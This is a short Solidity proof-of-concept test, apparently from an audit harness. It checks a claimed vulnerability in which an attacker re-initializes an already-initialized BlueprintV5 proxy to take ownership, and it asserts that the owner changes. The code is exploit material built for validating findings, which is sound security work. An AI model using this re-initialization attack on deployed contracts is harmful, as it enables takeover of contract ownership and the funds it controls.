// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address ownerBefore = blueprint.owner();

        // Claimed vulnerability: attacker re-initializes the already-initialized proxy
        // and takes ownership. This should be forbidden by reinitializer(5).
        bool ok = _bypass(
            "reinitialize",
            address(blueprint),
            abi.encodeCall(BlueprintV5.initialize, ())
        );
        assertTrue(ok, "reinitialize did not succeed");

        // Harmful outcome: ownership was taken over by the attacker
        assertTrue(blueprint.owner() != ownerBefore, "ownership not taken over");
    }
}
